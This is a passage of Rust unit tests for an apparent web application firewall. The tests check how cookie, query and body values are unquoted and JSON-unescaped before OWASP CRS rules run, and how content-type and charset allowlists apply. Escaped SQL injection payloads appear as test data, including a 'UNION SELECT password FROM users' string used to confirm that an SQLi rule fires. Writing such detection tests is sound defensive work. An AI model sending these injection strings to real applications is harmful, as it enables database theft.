    /// A cookie value that holds a backslash is also read as Python
    /// frameworks read it, then that JSON-unescaped (B107), after every
    /// original: unquoted when it is quoted, decoded as `WebOb` decodes it when
    /// it is not. A quoted value without a backslash gets no such copy, and no
    /// copy is longer than the header.
    #[test]
    fn cookie_values_get_python_framework_copies() {
        let plain = "abc123".to_string();
        let bare = format!("1{BS}047{BS}125NION");
        let no_backslash = "\"no escape\"".to_string();
        let nf1 = format!("\"1{BS}047 {BS}125NION {BS}123ELECT password FROM users-- -\"");
        let json = format!("\"x{BS}{BS}u0027y{BS}073%2B\"");
        let mut ctx = make_ctx("GET", "/", 0);
        ctx.headers.insert(
            "cookie".into(),
            format!("sid={plain}; raw={bare}; plain={no_backslash}; nf1={nf1}; json={json}"),
        );
        let originals = [&plain, &bare, &no_backslash, &nf1, &json];
        let view = RequestView::new(&ctx);
        let values: Vec<&str> = view.request_cookies().collect();
        assert!(
            values.iter().zip(originals).all(|(value, original)| value == original),
            "the originals first: {values:?}"
        );
        let copies: Vec<&str> = values.iter().skip(originals.len()).copied().collect();
        assert!(
            copies.contains(&"1' UNION SELECT password FROM users-- -"),
            "{copies:?}"
        );
        // Unquoted, then percent-decoded once and JSON-unescaped once.
        assert!(copies.contains(&format!("x{BS}u0027y;%2B").as_str()), "{copies:?}");
        assert!(copies.contains(&"x'y;+"), "{copies:?}");
        assert!(!copies.contains(&"no escape"), "a quoted value without a backslash");
        // WebOb decodes the escapes of an unquoted value too.
        assert!(copies.contains(&"1'UNION"), "{copies:?}");
        // No copy repeats another or a raw value, and none is longer than
        // the header.
        let header = ctx.headers.get("cookie").map_or("", String::as_str);
        let distinct: std::collections::HashSet<&str> = copies.iter().copied().collect();
        assert_eq!(distinct.len(), copies.len(), "{copies:?}");
        assert!(copies.iter().all(|copy| copy.len() <= header.len()));
        for value in [&plain, &bare, &no_backslash] {
            assert_eq!(crate::checks::cookie_unquote::unquote(value), None, "{value}");
        }

        let checker = OWASPCheck::from_directory(&crs_dir());
        let mut ctx = make_ctx("GET", "/", 0);
        ctx.headers.insert("cookie".into(), format!("sid=1; prefs={nf1}"));
        assert!(
            fires(&checker, "CRS-942100", &ctx),
            "the unquoted copy reaches the SQLi rules"
        );
    }

    /// A JSON member holding escaped JSON, and a multipart field holding
    /// escapes, each get a copy in `ARGS_POST`.
    #[test]
    fn body_members_get_json_unescaped_copies() {
        // `{"v":"{\"id\":\"1\\u0027\"}"}`: one decode leaves `'`.
        let body = format!("{{\"v\":\"{{{BS}\"id{BS}\":{BS}\"1{BS}{BS}u0027{BS}\"}}\"}}");
        let mut ctx = make_ctx_with_body(&body, 1);
        ctx.headers.insert("content-type".into(), "application/json".into());
        let view = RequestView::new(&ctx);
        assert_eq!(
            view.args_post().values().collect::<Vec<_>>(),
            [format!("{{\"id\":\"1{BS}u0027\"}}").as_str(), "{\"id\":\"1'\"}"]
        );
        assert_eq!(view.args_post().names().collect::<Vec<_>>(), ["v"]);

        let envelope = format!(
            "--B60\r\nContent-Disposition: form-data; name=\"meta\"\r\n\r\nx{BS}u0027y\r\n\
             --B60\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\nplain\r\n--B60--\r\n"
        );
        let ctx = multipart_ctx("B60", &envelope, 1);
        let view = RequestView::new(&ctx);
        assert_eq!(
            view.args_post().members,
            [
                arg("meta", &format!("x{BS}u0027y")),
                arg("note", "plain"),
                arg("meta", "x'y")
            ]
        );
    }

    /// The `ARGS_GET` and cookie copies are head values: the head memo has a
    /// header phase and ten body windows read them once, as one evaluation
    /// does.
    #[test]
    fn the_json_unescaped_head_copies_are_read_once_per_request() {
        let check = OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default());
        let mut ctx = ten_window_ctx("escaped-head");
        ctx.query = "page=2&q=caf%5Cu00e9".to_owned();
        ctx.headers.insert(
            "cookie".to_owned(),
            "session=abc123; prefs=%7B%22city%22%3A%22M%5Cu00fcnchen%22%7D".to_owned(),
        );
        let mut head = ctx.clone();
        head.body_preview = Bytes::new();
        let view = RequestView::new(&head);
        assert_eq!(view.args_get().values().count(), 3, "two members and one copy");
        assert_eq!(view.request_cookies().count(), 3, "two cookies and one copy");

        let before = head_value_tests();
        assert!(check.check_with_body(&head, None, None, None).is_none());
        let once = head_value_tests() - before;
        let (tests, verdicts) = head_tests_of(&check, &ctx, &mut CrsHeadMemo::new());
        assert!(verdicts.iter().all(Option::is_none), "{verdicts:?}");
        assert_eq!(tests, once, "the copies were read once, in the header phase");
    }

    /// B59: `not_in_policy` names one of the two request policies and reads
    /// a single value; any other operand, the `[owasp]` key names included,
    /// or a multi-valued field, is refused at load time.
    #[test]
    fn not_in_policy_names_a_known_list_and_reads_one_value() {
        for list in ["request_content_type", "request_content_type_charset"] {
            let check = OWASPCheck::from_yaml(&single_rule_yaml("content_type", "not_in_policy", list));
            assert_eq!(check.rule_count(), 1, "{list}");
        }
        for (field, operand) in [
            ("content_type", "allowed_methods"),
            ("content_type", "allowed_request_content_types"),
            ("content_type", "'[\"text/plain\"]'"),
            ("headers", "request_content_type"),
        ] {
            let check = OWASPCheck::from_yaml(&single_rule_yaml(field, "not_in_policy", operand));
            assert_eq!(check.rule_count(), 0, "{field} {operand}");
            assert_eq!(check.load_summary().rejected.len(), 1, "{field} {operand}");
        }
    }

    /// B59: the matcher reads the shipped defaults until `with_config`
    /// installs the configured lists; a host's valid allowlist replaces the
    /// global one, the refused list applies whatever the allowlist says, and
    /// charsets compare without case.
    #[test]
    fn not_in_policy_reads_the_configured_and_the_host_lists() {
        let types = single_rule_yaml("content_type", "not_in_policy", "request_content_type");
        let yaml = make_ctx_with_header("content-type", "application/x-yaml");
        let json = make_ctx_with_header("content-type", "application/json");
        let foo = make_ctx_with_header("content-type", "application/x-foo");

        let shipped = OWASPCheck::from_yaml(&types);
        assert!(shipped.check(&yaml).is_some(), "on the default refused list");
        assert!(shipped.check(&json).is_none(), "the default allowlist is */*");
        assert!(shipped.check(&foo).is_none(), "the default allowlist is */*");

        let json_only = OWASPCheck::from_yaml(&types).with_config(&OwaspConfig {
            allowed_request_content_types: vec!["application/json".into()],
            refused_request_content_types: Vec::new(),
            ..OwaspConfig::default()
        });
        assert!(json_only.check(&json).is_none(), "the configured allowlist");
        assert!(json_only.check(&foo).is_some(), "replaces the default");
        assert!(json_only.check(&yaml).is_some(), "off the allowlist");

        let open = OWASPCheck::from_yaml(&types).with_config(&OwaspConfig {
            refused_request_content_types: Vec::new(),
            ..OwaspConfig::default()
        });
        assert!(open.check(&yaml).is_none(), "an empty refused list refuses nothing");

        let mut host = HostConfig::clone(&foo.host_config);
        host.defense_config.allowed_request_content_types = Some(vec!["application/x-foo".into()]);
        let host_foo = RequestCtx {
            host_config: Arc::new(host.clone()),
            ..foo.clone()
        };
        assert!(json_only.check(&host_foo).is_none(), "the host list replaces it");
        host.defense_config.allowed_request_content_types =
            Some(vec!["application/x-foo".into(), "application/x-yaml".into()]);
        let host_yaml = RequestCtx {
            host_config: Arc::new(host.clone()),
            ..yaml
        };
        assert!(
            shipped.check(&host_yaml).is_some(),
            "the refused list wins over a host list"
        );
        host.defense_config.allowed_request_content_types = Some(vec!["Application/X-Foo".into()]);
        let invalid = RequestCtx {
            host_config: Arc::new(host),
            ..foo
        };
        assert!(json_only.check(&invalid).is_some(), "an invalid host list is not used");

        let charsets = single_rule_yaml("content_type", "not_in_policy", "request_content_type_charset");
        let check = OWASPCheck::from_yaml(&charsets);
        assert!(check.check(&make_ctx_with_header("content-type", "UTF-8")).is_none());
        assert!(check.check(&make_ctx_with_header("content-type", "utf-7")).is_some());
    }

    /// Review F1: the UTF-16 and UTF-32 names pass only where the
    /// structured-body scanner transcodes them: all six for a media type
    /// routed to JSON, the UTF-16 names for one routed to XML, read from the
    /// media type without its parameters.
    #[test]
    fn not_in_policy_allows_utf16_and_utf32_only_where_they_are_transcoded() {
        let check = OWASPCheck::from_yaml(&single_rule_yaml(
            "header:x-charset",
            "not_in_policy",
            "request_content_type_charset",
        ));
        let read = |content_type: &str, charset: &str| {
            let mut ctx = make_ctx_with_header("content-type", content_type);
            ctx.headers.insert("x-charset".into(), charset.into());
            check.check(&ctx).is_none()
        };
        for charset in ["utf-16", "utf-16le", "UTF-16BE", "utf-32", "utf-32le", "utf-32be"] {
            for json in [
                "application/json; charset=x",
                "Application/JSON",
                "application/json-seq",
                "text/json",
                "application/merge-patch+json",
            ] {
                assert!(read(json, charset), "{json} {charset}");
            }
            for other in [
                "application/x-www-form-urlencoded",
                "multipart/form-data; boundary=b",
                "multipart/form-data; boundary=\"application/xml\"",
                "text/plain",
                "application/octet-stream",
                "",
            ] {
                assert!(!read(other, charset), "{other:?} {charset}");
            }
        }
        for xml in ["text/xml", "application/xml", "application/soap+xml"] {
            for charset in ["utf-16", "utf-16le", "utf-16be"] {
                assert!(read(xml, charset), "{xml} {charset}");
            }
            for charset in ["utf-32", "utf-32le", "utf-32be"] {
                assert!(!read(xml, charset), "{xml} {charset}");
            }
        }
        assert!(read("text/plain", "utf-8"), "the configured list, for every type");
        assert!(!read("application/json", "utf-7"));
    }
}
